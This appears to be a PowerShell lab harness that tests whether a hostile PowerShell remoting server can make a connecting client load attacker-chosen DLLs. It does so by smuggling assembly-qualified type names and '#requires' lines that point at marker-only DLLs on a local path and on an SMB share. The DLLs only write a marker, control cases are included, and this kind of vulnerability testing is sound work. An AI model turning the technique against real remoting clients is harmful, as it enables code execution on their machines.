# H28 client side on a real Windows runner: PowerShell 7.7.1, a real SMB share, a hostile PSRP server
# (ssh stand-in) and marker-only DLLs. Only H28 cases, so it finishes quickly.
param([Parameter(Mandatory)][string]$Pwsh, [Parameter(Mandatory)][string]$Out, [string]$Shim, [string]$Python = 'python', [int]$Runs = 3)
$ErrorActionPreference = 'Stop'
$lab = (Resolve-Path (Join-Path $PSScriptRoot '..\lab')).Path
New-Item -ItemType Directory -Force $Out | Out-Null; $Out = (Resolve-Path $Out).Path
$work = Join-Path $Out 'work'; New-Item -ItemType Directory -Force $work | Out-Null
$script:rows = [System.Collections.Generic.List[object]]::new(); $results = Join-Path $Out 'h28-client-results.json'
function New-Dir { $d = Join-Path $work ([guid]::NewGuid().ToString('n').Substring(0, 10)); New-Item -ItemType Directory $d | Out-Null; $d }
function Invoke-Child([string]$Cwd, [string]$Command, [hashtable]$Env = @{}, [string]$File = $Pwsh, [string[]]$Arguments) {
    if (-not (Test-Path $Cwd)) { throw "missing folder $Cwd" }
    $psi = [Diagnostics.ProcessStartInfo]::new($File); $psi.WorkingDirectory = $Cwd; $psi.UseShellExecute = $false
    $psi.RedirectStandardOutput = $true; $psi.RedirectStandardError = $true; $psi.RedirectStandardInput = $true
    if (-not $Arguments) { $Arguments = '-NoProfile', '-Command', $Command }
    foreach ($a in $Arguments) { $psi.ArgumentList.Add($a) }
    $mark = Join-Path $work ("mark-" + [guid]::NewGuid().ToString('n').Substring(0, 10))
    foreach ($k in 'PSExecutionPolicyPreference', 'PSModulePath') { [void]$psi.Environment.Remove($k) }
    $psi.Environment['LAB_MARK'] = $mark; $psi.Environment['POWERSHELL_TELEMETRY_OPTOUT'] = '1'; $psi.Environment['POWERSHELL_UPDATECHECK'] = 'Off'
    foreach ($e in $Env.GetEnumerator()) { $psi.Environment[$e.Key] = $e.Value }
    $p = [Diagnostics.Process]::Start($psi); $p.StandardInput.Close(); $o = $p.StandardOutput.ReadToEndAsync(); $x = $p.StandardError.ReadToEndAsync()
    if (-not $p.WaitForExit(120000)) { $p.Kill($true) }
    [pscustomobject]@{ Id = $p.Id; Mark = if (Test-Path $mark) { Get-Content -Raw $mark } else { $null }; Out = $o.Result + $x.Result }
}
function Add-Row($Name, $Expect, $Hit, $Detail, $Status = 'ran') {
    $script:rows.Add([pscustomobject]@{ Case = $Name; Expect = $Expect; Status = $Status; Hit = $Hit; Detail = "$Detail" })
    ConvertTo-Json -InputObject $script:rows | Set-Content $results
    Write-Host ("{0,-58} expect={1,-4} hit={2,-5} {3}" -f $Name, $Expect, $(if ($Status -eq 'ran') { $Hit } else { 'NOT RUN' }), ("$Detail" -replace '\s+', ' '))
}
function Add-NotRun($Name, $Why) { Add-Row $Name 'open' $null $Why 'could not run' }
function Test-Case([string]$Name, [string]$Expect, [scriptblock]$Setup, [string]$Command, [hashtable]$Env = @{}, [int]$Count = $Runs) {
    for ($i = 1; $i -le $Count; $i++) {
        $d = & $Setup; $r = Invoke-Child $d $Command $Env
        $hit = "$($r.Mark)" -match "^pid=$($r.Id)(;|$)"
        if (-not $r.Mark -and $r.Out -match 'LAB-STOP: (.*)') { Add-NotRun "$Name #$i" $Matches[1]; continue }
        Add-Row "$Name #$i" $Expect $hit $(if ($r.Mark) { "shell=$($r.Id) $($r.Mark)" } else { "shell=$($r.Id) out=" + $r.Out.Substring(0, [Math]::Min(260, $r.Out.Length)) })
    }
}
function New-RemoteEnv([string]$Plan, [hashtable]$More = @{}) { $h = @{ PATH = $Shim + [IO.Path]::PathSeparator + $env:PATH; LAB_DIR = $lab; LAB_PLAN = $Plan; LAB_EVIL = '1' }; foreach ($m in $More.GetEnumerator()) { $h[$m.Key] = $m.Value }; $h }
$empty = { New-Dir }
$c = $env:COMPUTERNAME; $ip = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notmatch '^(127|169\.254)\.' } | Select-Object -First 1).IPAddress
$connect = 'try { $s = New-PSSession -HostName evil -UserName bob -ErrorAction Stop } catch { [Console]::WriteLine("LAB-STOP: no connection: " + $_.Exception.Message); exit 3 }; $s.State; Start-Sleep 3'

# --- build the marker DLLs
$dlldir = Join-Path $work 'dll'; $script:built = @()
try { & "$lab/mix/build.ps1" -Out $dlldir -Pwsh $Pwsh -Python $Python; $j = Get-Content -Raw "$dlldir/dll.json" | ConvertFrom-Json; $script:built = @($j.Built); foreach ($f in $j.Failed) { Add-NotRun "DLL $f" 'not built, see the name for the reason' } }
catch { Add-NotRun 'build the DLLs' $_.Exception.Message }
Write-Host "DLLs built: $($script:built -join ', ')"
function Test-Dll([string]$Where, [string]$Path) {
    foreach ($n in $script:built | Where-Object { $_ -eq 'Conv' -or $IsWindows }) {
        $n2 = $n; $text = { param($file) if ($n2 -eq 'Conv') { "#requires -Modules ([E, $file]::A)" } else { "`$x = [Base, $file]1" } }
        $p = $Path.Replace('\', '/')
        Test-Case "DLL $n, connect only, $Where" $(if ($n -eq 'MixCli') { 'open' } else { 'hit' }) $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_ACT = (& $text "$p/$n") })
        Test-Case "DLL control: $n, file absent, $Where" 'none' $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_ACT = (& $text "$p/absent") })
        if ($n -ne 'Conv') {
            Test-Case "DLL $n, unrequested Prompt call, $Where" $(if ($n -eq 'MixCli') { 'open' } else { 'hit' }) $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_PROMPT = "Base, $p/$n" })
            Test-Case "DLL control: $n, Prompt call, file absent, $Where" 'none' $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_PROMPT = "Base, $p/absent" })
        }
    }
}
Test-Dll 'local path' $dlldir
Test-Case 'DLL control: Prompt call with an ordinary type' 'none' $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_PROMPT = 'System.String' })
Test-Case 'DLL control: harmless type name' 'none' $empty $connect (New-RemoteEnv 'plan_bp.py' @{ LAB_ACT = '$x = [int]1' })

# --- a real SMB share (New-SmbShare) holding the same DLLs
$script:shared = $false; $share = New-Dir
try {
    Copy-Item "$dlldir/*.dll" $share -ErrorAction SilentlyContinue
    New-SmbShare -Name h28share -Path $share -ReadAccess (whoami) | Out-Null; $script:shared = $true
    Test-Dll "\\$c\h28share" "\\$c\h28share"
} finally { if ($script:shared) { Remove-SmbShare -Name h28share -Force -ErrorAction Ignore } }
$ran = @($script:rows | Where-Object Status -EQ 'ran'); $not = @($script:rows | Where-Object Status -NE 'ran')
$bad = @($ran | Where-Object { ($_.Expect -eq 'hit' -and -not $_.Hit) -or ($_.Expect -eq 'none' -and $_.Hit) })
Write-Host "`nSUMMARY $($ran.Count) runs, $(@($ran | Where-Object Hit).Count) hits, $($bad.Count) not as expected, $($not.Count) COULD NOT RUN"
$bad | ForEach-Object { Write-Host "  unexpected: $($_.Case)" }; $not | ForEach-Object { Write-Host "  could not run: $($_.Case): $($_.Detail)" }
exit 0
